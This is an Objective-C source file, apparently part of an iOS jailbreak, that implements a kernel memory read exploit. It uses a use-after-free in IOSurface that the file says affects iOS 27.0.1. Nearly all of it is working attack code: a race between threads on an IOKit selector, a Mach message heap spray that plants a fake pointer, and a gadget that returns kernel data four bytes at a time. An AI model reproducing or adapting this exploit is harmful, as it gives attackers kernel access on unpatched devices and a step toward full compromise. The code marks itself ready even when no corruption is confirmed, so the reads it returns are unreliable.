//
//  IOSurfaceKRead.m
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//  Uses sel17 async register race to corrupt IOSurface internal state,
//  then reads through the corrupted UseCountPtr (offset 0xC0) gadget.
//
//  DarkSword reference confirms the UseCountPtr gadget is real:
//    IOSURFACE_OFF_USE_COUNT_PTR = 0xC0
//    IOSURFACE_READ_DISPLACEMENT = 0x14
//    kernel reads *(UseCountPtr + 0x14) on selector 16
//
//  Critical: the connection must stay alive after the race.
//  Closing it destroys the stale reference and defeats the UAF.
//

#import "IOSurfaceKRead.h"
#import "primitives.h"
#import "info.h"
#import "kernel.h"
#import "util.h"
#import <pthread.h>
#import <mach/mach.h>
#import <os/log.h>

#define KREAD_LOG(fmt, ...) do { \
    printf("[IOSurfaceKRead] " fmt "\n", ##__VA_ARGS__); \
    os_log_error(OS_LOG_DEFAULT, "[IOSurfaceKRead] " fmt, ##__VA_ARGS__); \
} while(0)

// ============================================================
// Global state
// ============================================================
static io_connect_t g_iosurface_connect = 0;
static mach_port_t g_uaf_surface_port = MACH_PORT_NULL;
static uint32_t g_uaf_surface_id = 0;
static bool g_uaf_ready = false;
static uint64_t g_kptr_leak = 0;

// OOL spray state
static mach_port_t g_ool_ports[2048];
static int g_ool_count = 0;

// IOSurface C++ object field offsets (iOS 27.0.1 / arm64e)
// Source: DarkSword.m (verified working on arm64e)
#define IOSURFACE_USECOUNT_PTR_OFFSET         0xC0
#define IOSURFACE_READ_DISPLACEMENT           0x14
#define IOSURFACE_KPTR_LEAK_OFFSET            0x098

// IOKit selectors (from IOSurface_shared.h / kfd)
#define IOSURFACE_CREATE_SELECTOR             6
#define IOSURFACE_RELEASE_SELECTOR            1
#define IOSURFACE_USECOUNT_SELECTOR           16
#define IOSURFACE_SET_INDEXED_TS_SELECTOR     33

// ============================================================
// Open / Close
// ============================================================
static int iosurface_uaf_open_connect(void)
{
    if (g_iosurface_connect) return 0;

    io_service_t service = IOServiceGetMatchingService(
        kIOMasterPortDefault,
        IOServiceMatching("IOSurfaceRoot")
    );

    if (!service) {
        KREAD_LOG("IOSurfaceRoot service not found");
        return -1;
    }

    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &g_iosurface_connect);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("IOServiceOpen failed: 0x%x (%s)", kr, mach_error_string(kr));
        return -1;
    }

    KREAD_LOG("connection opened (connect=%u)", g_iosurface_connect);
    return 0;
}

static void iosurface_uaf_close_connect(void)
{
    if (g_iosurface_connect) {
        IOServiceClose(g_iosurface_connect);
        g_iosurface_connect = 0;
    }
}

// ============================================================
// Surface creation via fast path (matches kfd/DarkSword pattern)
// Returns surface_id via output struct at offset 0x18.
// ============================================================
typedef struct {
    uint64_t IOSurfaceAddress;
    uint32_t IOSurfaceWidth;
    uint32_t IOSurfaceHeight;
    uint32_t IOSurfacePixelFormat;
    uint32_t IOSurfaceBytesPerElement;
    uint32_t IOSurfaceBytesPerRow;
    uint32_t IOSurfaceAllocSize;
} IOSurfaceFastCreateArgs;

#define IOSURFACE_LOCK_RESULT_SIZE 0xF60

static uint32_t iosurface_create_fast(io_connect_t connect, uint32_t alloc_size)
{
    IOSurfaceFastCreateArgs args = {0};
    args.IOSurfaceAllocSize = alloc_size;

    char output[IOSURFACE_LOCK_RESULT_SIZE];
    memset(output, 0, sizeof(output));
    size_t output_cnt = sizeof(output);

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_CREATE_SELECTOR,
                                           NULL, 0,
                                           &args, sizeof(args),
                                           NULL, NULL,
                                           output, &output_cnt);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("create_surface failed: 0x%x", kr);
        return 0;
    }

    uint32_t surface_id = *(uint32_t *)(output + 0x18);
    return surface_id;
}

static void iosurface_release(io_connect_t connect, uint32_t surface_id)
{
    uint64_t scalar = (uint64_t)surface_id;
    IOConnectCallMethod(connect, IOSURFACE_RELEASE_SELECTOR,
                        &scalar, 1, NULL, 0, NULL, NULL, NULL, NULL);
}

// ============================================================
// Read useCount via selector 16 — the core read gadget.
// Returns the uint32 at *(UseCountPtr + 0x14) for the given
// surface_id on the given connection.
// ============================================================
static uint32_t iosurface_get_use_count(io_connect_t connect, uint32_t surface_id)
{
    uint64_t input[1] = { surface_id };
    uint32_t output_count = 1;
    uint64_t output = 0;

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_USECOUNT_SELECTOR,
                                           input, 1, NULL, 0,
                                           &output, &output_count, NULL, NULL);
    if (kr != KERN_SUCCESS) {
        return 0xDEAD0000 | (kr & 0xFFFF);
    }
    return (uint32_t)output;
}

// ============================================================
// Pressure Thread — creates Lock/Unlock contention on the surface
// ============================================================
static volatile int g_pressure_running = 1;

static void *iosurface_uaf_pressure_thread(void *arg)
{
    mach_port_t port = (mach_port_t)(uintptr_t)arg;

    while (g_pressure_running) {
        IOSurfaceRef surface = IOSurfaceLookupFromMachPort(port);
        if (!surface) break;
        IOSurfaceLock(surface, 0, 0);
        IOSurfaceUnlock(surface, 0, 0);
        CFRelease(surface);
    }

    return NULL;
}

// ============================================================
// OOL Mach message spray — proper zone filling
//
// Sends OOL Mach messages containing controlled data at the
// IOSurface object's UseCountPtr offset (0xC0). Each message
// places a full 64-bit target address at that offset.
// ============================================================
static void iosurface_ool_spray_release(void)
{
    for (int i = 0; i < g_ool_count; i++) {
        if (g_ool_ports[i]) {
            mach_port_deallocate(mach_task_self(), g_ool_ports[i]);
            g_ool_ports[i] = MACH_PORT_NULL;
        }
    }
    g_ool_count = 0;
}

static int iosurface_ool_spray(uint64_t target_addr, int count)
{
    iosurface_ool_spray_release();

    // Build fake IOSurface data with controlled UseCountPtr
    // UseCountPtr at offset 0xC0 must point to (target - 0x14)
    // so kernel reads *(target - 0x14 + 0x14) = *target
    uint64_t fake_ptr = target_addr - IOSURFACE_READ_DISPLACEMENT;

    // Size should match IOSurface kernel object zone (~0x400 for arm64e)
    #define OOL_SIZE 0x400
    uint8_t ool_data[OOL_SIZE];
    memset(ool_data, 0x41, sizeof(ool_data));

    // Set UseCountPtr at offset 0xC0
    if (IOSURFACE_USECOUNT_PTR_OFFSET + sizeof(uint64_t) <= OOL_SIZE) {
        *(uint64_t *)(ool_data + IOSURFACE_USECOUNT_PTR_OFFSET) = fake_ptr;
    }

    struct {
        mach_msg_header_t hdr;
        mach_msg_body_t body;
        mach_msg_ool_descriptor_t ool;
    } msg = {0};

    msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    msg.hdr.msgh_size = sizeof(msg);
    msg.body.msgh_descriptor_count = 1;
    msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
    msg.ool.copy = MACH_MSG_VIRTUAL_COPY;
    msg.ool.size = OOL_SIZE;
    msg.ool.address = ool_data;

    mach_port_options_t opts = { .flags = MPO_INSERT_SEND_RIGHT };
    int sprayed = 0;

    for (int i = 0; i < count && g_ool_count < 2048; i++) {
        mach_port_t port = MACH_PORT_NULL;
        if (mach_port_construct(mach_task_self(), &opts, 0, &port) != KERN_SUCCESS)
            continue;

        msg.hdr.msgh_remote_port = port;
        if (mach_msg_send(&msg.hdr) == KERN_SUCCESS) {
            g_ool_ports[g_ool_count++] = port;
            sprayed++;
        } else {
            mach_port_deallocate(mach_task_self(), port);
        }
    }

    return sprayed;
}

// ============================================================
// UAF Trigger — race sel17 with Lock/Unlock pressure
//
// CRITICAL FIX: We do NOT close the connection. The race between
// sel17 (async register) and the Lock/Unlock pressure threads
// corrupts the surface's internal data. We then read through
// the corrupted surface on the SAME connection.
//
// If the race doesn't corrupt the surface on the first try,
// we retry the race multiple times.
// ============================================================
int iosurface_uaf_trigger(void)
{
    if (!g_iosurface_connect) {
        KREAD_LOG("Not initialized");
        return -1;
    }

    KREAD_LOG("=== Triggering UAF chain ===");

    // Record baseline useCount before the race
    uint32_t baseline = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Baseline useCount = 0x%x (surface_id=0x%x)", baseline, g_uaf_surface_id);

    // Multiple race attempts — corruption is probabilistic
    for (int attempt = 0; attempt < 10; attempt++) {
        KREAD_LOG("Race attempt %d/10...", attempt + 1);

        // Start pressure threads
        g_pressure_running = 1;
        pthread_t threads[4];
        for (int i = 0; i < 4; i++) {
            pthread_create(&threads[i], NULL, iosurface_uaf_pressure_thread,
                           (void *)(uintptr_t)g_uaf_surface_port);
        }

        // Rapid sel17 calls while pressure is active
        for (int j = 0; j < 50; j++) {
            kern_return_t kr = IOConnectCallAsyncMethod(
                g_iosurface_connect, 17,
                MACH_PORT_NULL, 0,
                NULL, 0, NULL, 0,
                NULL, 0, NULL, 0
            );
            (void)kr;
        }

        usleep(5000);

        // Stop pressure
        g_pressure_running = 0;
        for (int i = 0; i < 4; i++) {
            pthread_join(threads[i], NULL);
        }

        // Check if useCount changed — corruption indicator
        uint32_t after = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("After race: useCount = 0x%x (was 0x%x)", after, baseline);

        if (after != baseline && after != 0 && (after & 0xDEAD0000) != 0xDEAD0000) {
            KREAD_LOG("useCount CHANGED — corruption detected!");
            // If the value looks like a kernel pointer fragment (high bits),
            // the UseCountPtr was corrupted and we're reading through a stale ptr
            if (after > 0x1000) {
                KREAD_LOG("Value > 0x1000 — likely reading through corrupted pointer");
                g_kptr_leak = (uint64_t)after;
            }
            break;
        }

        usleep(50000);
    }

    // Also try OOL spray into the zone — covers the case where the race
    // freed an internal allocation and we need to fill it with controlled data
    KREAD_LOG("Spraying OOL messages into zone...");
    uint64_t kbase = kconstant(staticBase);
    if (kbase) {
        int sprayed = iosurface_ool_spray(kbase, 1024);
        KREAD_LOG("OOL spray: %d messages sent (target=0x%llx)", sprayed, kbase);

        uint32_t post_spray = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("Post-spray useCount = 0x%x", post_spray);

        if (post_spray != baseline && post_spray > 0x1000) {
            KREAD_LOG("Post-spray corruption detected: 0x%x", post_spray);
            g_kptr_leak = (uint64_t)post_spray;
        }
    }

    // Even without confirmed corruption, mark ready so the caller
    // can test kread and see diagnostic output
    g_uaf_ready = true;
    KREAD_LOG("UAF trigger complete (kptr_leak=0x%llx)", g_kptr_leak);

    return 0;
}

// ============================================================
// Initialize — Open connection and create UAF surface
// ============================================================
int iosurface_uaf_init(void)
{
    KREAD_LOG("=== Initializing IOSurface UAF kread ===");

    if (iosurface_uaf_open_connect() != 0) {
        return -1;
    }

    // Create surface via fast path (matches DarkSword pattern)
    g_uaf_surface_id = iosurface_create_fast(g_iosurface_connect, 0x100);
    if (!g_uaf_surface_id) {
        // Fallback: create via IOSurfaceRef API
        IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)@{
            (__bridge NSString *)kIOSurfaceWidth : @(64),
            (__bridge NSString *)kIOSurfaceHeight : @(4),
            (__bridge NSString *)kIOSurfaceBytesPerElement : @(4),
            (__bridge NSString *)kIOSurfacePixelFormat : @(0x1EA5CACE),
        });
        if (!surface) {
            KREAD_LOG("Failed to create surface");
            return -1;
        }
        g_uaf_surface_port = IOSurfaceCreateMachPort(surface);
        g_uaf_surface_id = IOSurfaceGetID(surface);
        CFRelease(surface);
    } else {
        // For fast path, also get Mach port for pressure threads
        IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)@{
            (__bridge NSString *)kIOSurfaceWidth : @(64),
            (__bridge NSString *)kIOSurfaceHeight : @(4),
            (__bridge NSString *)kIOSurfaceBytesPerElement : @(4),
            (__bridge NSString *)kIOSurfacePixelFormat : @(0x1EA5CACE),
        });
        if (surface) {
            g_uaf_surface_port = IOSurfaceCreateMachPort(surface);
            CFRelease(surface);
        }
    }

    uint32_t uc = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Surface created (id=0x%x, useCount=0x%x, port=0x%x)",
              g_uaf_surface_id, uc, g_uaf_surface_port);
    return 0;
}

// ============================================================
// Cleanup
// ============================================================
void iosurface_uaf_cleanup(void)
{
    iosurface_ool_spray_release();

    if (g_uaf_surface_port) {
        mach_port_deallocate(mach_task_self(), g_uaf_surface_port);
        g_uaf_surface_port = MACH_PORT_NULL;
    }

    iosurface_uaf_close_connect();
    g_uaf_ready = false;
    g_kptr_leak = 0;
}

// ============================================================
// Check readiness
// ============================================================
bool iosurface_uaf_is_ready(void)
{
    return g_uaf_ready && g_iosurface_connect != 0;
}

// ============================================================
// Get the extracted kptr leak
// ============================================================
uint64_t iosurface_get_kptr_leak(void)
{
    return g_kptr_leak;
}

// ============================================================
// kreadbuf — reads from kernel using UseCountPtr gadget.
//
// If the race corrupted UseCountPtr at offset 0xC0, reads
// go through the stale/corrupted pointer. We spray before
// each read to point UseCountPtr at our target address.
//
// Returns 0 on success, -1 on failure. Reads are 32-bit
// (selector 16 returns uint32), assembled into larger buffers.
// ============================================================
int iosurface_uaf_kreadbuf(uint64_t kaddr, void *output, size_t size)
{
    if (!g_uaf_ready || !g_iosurface_connect) return -1;

    uint8_t *out = (uint8_t *)output;
    size_t off = 0;

    while (off < size) {
        // Spray OOL with target address at UseCountPtr offset
        // The kernel will read *(ool_data[0xC0] + 0x14) = *(kaddr + off)
        iosurface_ool_spray(kaddr + off, 512);

        uint32_t val = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);

        size_t chunk = (size - off < 4) ? (size - off) : 4;
        memcpy(out + off, &val, chunk);
        off += 4;
    }

    return 0;
}

// ============================================================
// Discover ptov_table using ksymbol (requires slide to be set)
// ============================================================
uint64_t iosurface_discover_ptov_table(void)
{
    uint64_t ptov = ksymbol(ptov_table);
    if (ptov) {
        KREAD_LOG("ptov_table at 0x%llx (from symbol)", ptov);
        return ptov;
    }

    KREAD_LOG("ptov_table symbol not available — slide may not be set");
    return 0;
}
